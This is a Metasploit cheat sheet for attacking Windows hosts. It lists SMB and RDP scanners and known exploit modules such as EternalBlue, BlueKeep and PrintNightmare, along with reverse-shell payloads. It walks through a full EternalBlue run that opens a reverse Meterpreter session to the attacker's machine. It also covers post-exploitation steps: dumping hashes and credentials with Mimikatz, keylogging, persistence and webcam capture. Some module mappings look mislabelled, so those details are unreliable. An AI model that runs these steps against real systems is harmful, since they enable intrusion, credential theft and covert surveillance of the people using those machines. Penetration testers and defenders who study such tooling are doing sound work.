# Metasploit Cheat Sheet for Windows Targets

## Starting Metasploit
```bash
msfconsole          # Start Metasploit console
msfupdate           # Update Metasploit modules
```

---

## Basic Commands
| Action                  | Command                        |
|-------------------------|--------------------------------|
| Search module           | `search <keyword>`             |
| Use module              | `use <module_path>`            |
| Show options            | `show options`                 |
| Set option              | `set <OPTION> <value>`         |
| Run exploit             | `run` or `exploit`             |
| List sessions           | `sessions -l`                  |
| Interact with session   | `sessions -i <id>`             |

---

## Useful Scanners for Windows

| Name                              | Module Path                             | Usage Example                        |
|------------------------------------|-----------------------------------------|--------------------------------------|
| SMB Version Scanner                | auxiliary/scanner/smb/smb_version       | `use auxiliary/scanner/smb/smb_version` |
| SMB Login Brute Force              | auxiliary/scanner/smb/smb_login         | `use auxiliary/scanner/smb/smb_login` |
| NetBIOS Name Service               | auxiliary/scanner/netbios/nbname        | `use auxiliary/scanner/netbios/nbname` |
| MSRPC Enumeration                  | auxiliary/scanner/dcerpc/endpoint_mapper| `use auxiliary/scanner/dcerpc/endpoint_mapper` |
| SMB Share Enumeration              | auxiliary/scanner/smb/smb_enumshares    | `use auxiliary/scanner/smb/smb_enumshares` |
| SMB Pipe Enumeration               | auxiliary/scanner/smb/smb_enumpipes     | `use auxiliary/scanner/smb/smb_enumpipes` |
| Port Scanner                       | auxiliary/scanner/portscan/tcp          | `use auxiliary/scanner/portscan/tcp` |
| Service Enumeration                | auxiliary/scanner/smb/smb_enumservices  | `use auxiliary/scanner/smb/smb_enumservices` |
| Windows Gather Enum (users/groups) | auxiliary/gather/windows_enum_users     | `use auxiliary/gather/windows_enum_users` |

---

## Common Windows Exploits

| Name                       | Module Path                                 | Usage Example                        |
|----------------------------|---------------------------------------------|--------------------------------------|
| EternalBlue (MS17-010)     | exploit/windows/smb/ms17_010_eternalblue    | `use exploit/windows/smb/ms17_010_eternalblue` |
| SMBGhost (CVE-2020-0796)   | exploit/windows/smb/smbghost                | `use exploit/windows/smb/smbghost`   |
| MS08-067                   | exploit/windows/smb/ms08_067_netapi         | `use exploit/windows/smb/ms08_067_netapi` |
| PrintNightmare             | exploit/windows/printnightmare/cve_2021_34527| `use exploit/windows/printnightmare/cve_2021_34527` |
| BlueKeep (RDP)             | exploit/windows/rdp/cve_2019_0708_bluekeep  | `use exploit/windows/rdp/cve_2019_0708_bluekeep` |
| Token Impersonation        | post/windows/manage/execute_powershell      | `use post/windows/manage/execute_powershell` |
| Local Priv Esc (Juicy Potato)| exploit/windows/local/juicy_potato        | `use exploit/windows/local/juicy_potato` |

---

## Common Windows Payloads

| Name                      | Payload Path                                | Usage Example                        |
|---------------------------|---------------------------------------------|--------------------------------------|
| Reverse TCP Shell         | windows/meterpreter/reverse_tcp             | `set PAYLOAD windows/meterpreter/reverse_tcp` |
| Reverse HTTPS             | windows/meterpreter/reverse_https           | `set PAYLOAD windows/meterpreter/reverse_https` |
| Bind TCP Shell            | windows/meterpreter/bind_tcp                | `set PAYLOAD windows/meterpreter/bind_tcp` |
| PowerShell Reverse TCP    | windows/powershell_reverse_tcp              | `set PAYLOAD windows/powershell_reverse_tcp` |
| Shell Reverse TCP         | windows/shell/reverse_tcp                   | `set PAYLOAD windows/shell/reverse_tcp` |
| VNC Inject                | windows/vncinject/reverse_tcp               | `set PAYLOAD windows/vncinject/reverse_tcp` |

---

## Example: EternalBlue Exploit

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <target_ip>
set LHOST <your_ip>
set PAYLOAD windows/meterpreter/reverse_tcp
set LPORT <your_port>
run
```

---

## Post-Exploitation Modules

| Name                           | Module Path                                 |
|--------------------------------|---------------------------------------------|
| Hashdump (dump SAM hashes)     | post/windows/gather/hashdump                |
| Mimikatz (dump creds)          | post/windows/gather/credentials/mimikatz    |
| Screenshot                    | post/windows/manage/screen_capture          |
| Keylog                         | post/windows/capture/keylog_recorder        |
| Persistence                    | post/windows/manage/persistence             |
| Enum Domain Accounts           | post/windows/gather/enum_domain_accounts    |
| Dump LSA Secrets               | post/windows/gather/lsa_secrets             |

---

## Useful Commands

| Action                  | Command                        |
|-------------------------|--------------------------------|
| Background session      | `background`                   |
| Upload file             | `upload <local> <remote>`      |
| Download file           | `download <remote> <local>`    |
| Get system info         | `sysinfo`                      |
| Get user tokens         | `getuid`                       |
| List processes          | `ps`                           |
| Migrate process         | `migrate <pid>`                |
| Get webcam shot         | `webcam_snap`                  |

---

## Tips

- Use `info <module>` for details on any module.
- Use `options` to see required settings.
- Always set `LHOST` (your IP) and `RHOSTS` (target IP).
- Use `exploit -j` to run as a job (background).
- Use `sessions -i <id>` to interact with a session.

---

## References

- [Metasploit Unleashed](https://www.offensive-security.com/metasploit-unleashed/)
- [Rapid7 Metasploit Docs](https://docs.rapid7.com/metasploit/)
- [Payload Reference](https://github.com/rapid7/metasploit-framework/wiki/Payloads)